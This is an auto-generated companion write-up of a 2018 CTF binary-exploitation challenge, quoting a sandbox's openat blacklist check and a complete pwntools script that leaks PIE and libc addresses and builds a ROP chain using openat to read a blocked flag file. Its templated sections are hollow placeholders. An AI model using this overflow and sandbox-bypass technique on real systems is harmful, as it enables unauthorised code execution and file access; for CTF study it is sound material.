# pwn01 writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C8AD1401E9E5611`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/whitehat-grandprix-2018/pwn01.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/pwn01.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for pwn01 writeup.

## Concept

Reproduce the documented solution for pwn01 writeup and recover the flag.

## Objective

Reproduce the documented solution for pwn01 writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
} else if (sysCall == SYSCALL_OPENAT) { // openat
    int dfd = regs.rdi;
    char actualpath[PATH_MAX+1];
    string fdPath = "/proc/";
    fdPath += to_string(global_child_id);
    fdPath += "/fd/";
    fdPath += to_string(dfd);
    memset(actualpath, 0, sizeof(actualpath));
    if (-1 != readlink(fdPath.c_str(), actualpath, sizeof(actualpath))) {
      string path = actualpath;
      path += "/";
      path += getCString(global_child_id, regs.rsi);
      if (fileInBlackList(path)) {
        gLog.log("Violation detected: opening file ", false); gLog.log(path);
        mKillChild();
        exitCode = EXIT_CODE_VIOLATION;
        break; // do not allow syscall to finish
      }
    } else {
      // false dfd
    }
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
openat()
       The openat() system call operates in exactly the same way as open(), except for the differences described here.

       If the pathname given in pathname is relative, then it is interpreted relative to the directory referred to by the  file  descriptor
       dirfd (rather than relative to the current working directory of the calling process, as is done by open() for a relative pathname).

       If pathname is relative and dirfd is the special value AT_FDCWD, then pathname is interpreted relative to the current working direc‐
       tory of the calling process (like open()).

       If pathname is absolute, then dirfd is ignored.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```py
from pwn import *

#r = process("/home/gift/run.sh")
r = remote("pwn01.grandprix.whitehatvn.com", 26129)
bin = ELF('./giftshop')
poprdi = 0x000000000000225f # pop rdi ; ret
poprsi = 0x0000000000002261 # pop rsi ; ret
poprdx = 0x0000000000002265 # pop rdx ; ret
putsplt = bin.plt['puts']
putsgot = bin.got['puts']
exitplt = bin.plt['exit']
main = 0xda0
pers = 0x0000000024EE
bss = 0x203206
stdin = 0x00203110

#context.log_level = 'debug'

r.recvuntil("here !")
r.recvline()
leak = int(r.recvline().strip(), 16)
print hex(leak)

piebase = leak - 0x2030d8
print "piebase: " + hex(piebase)
r.recvuntil("??")

r.sendline("q\x00/home/gift/../gift/flag.txt")
r.recvuntil("zz:")
r.sendline("q\x00/home/gift/../gift/flag.txt")

r.recvuntil("choice:")

print hex(poprdi+piebase)
print hex(putsgot+piebase)
print hex(putsplt+piebase)

r.sendline("1\x00" + "AAAABBBBCCCCDDDDEEEEFF" + p64(poprdi + piebase) + p64(putsgot + piebase) + p64(putsplt + piebase) + p64(main + piebase))
r.recvline()
libc = r.recvline()[:-1]
print "libc leak:" + libc[::-1].encode('hex')
libc = int(libc[::-1].encode("hex"), 16) - 0x6f690
print "libc: " + hex(libc)

r.recvuntil("here !")
r.recvline()
leak = int(r.recvline().strip(), 16)
print hex(leak)

piebase = leak - 0x2030d8
print "piebase: " + hex(piebase)
r.recvuntil("??")

r.sendline("q\x00/home/gift/../gift/flag.txt")

r.recvuntil("zz:")
r.sendline("q\x00/home/gift/../gift/flag.txt\x00")

r.recvuntil("choice:")

openoff = 0xf7030
openatoff = 0xf70f0
readoff = 0xf7250

#string loc = 0x203122

print hex(libc + openoff)
print hex(libc + readoff)

ropchain = [poprdi + piebase, 0x1234, poprsi + piebase, 0x203122 + piebase, poprdx + piebase, 0, openatoff + libc]
ropchain += [poprdi + piebase, 4, poprsi + piebase, bss + piebase, poprdx + piebase, 200, readoff + libc]
ropchain += [poprdi + piebase, bss + piebase, putsplt + piebase, exitplt + piebase]
payload = ""
for i in ropchain:
    payload += p64(i)

print repr(payload)
r.sendline("1\x00" + "AAAABBBBCCCCDDDDEEEEFF" + payload)

r.interactive()
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/whitehat-grandprix-2018/pwn01.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/pwn01.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
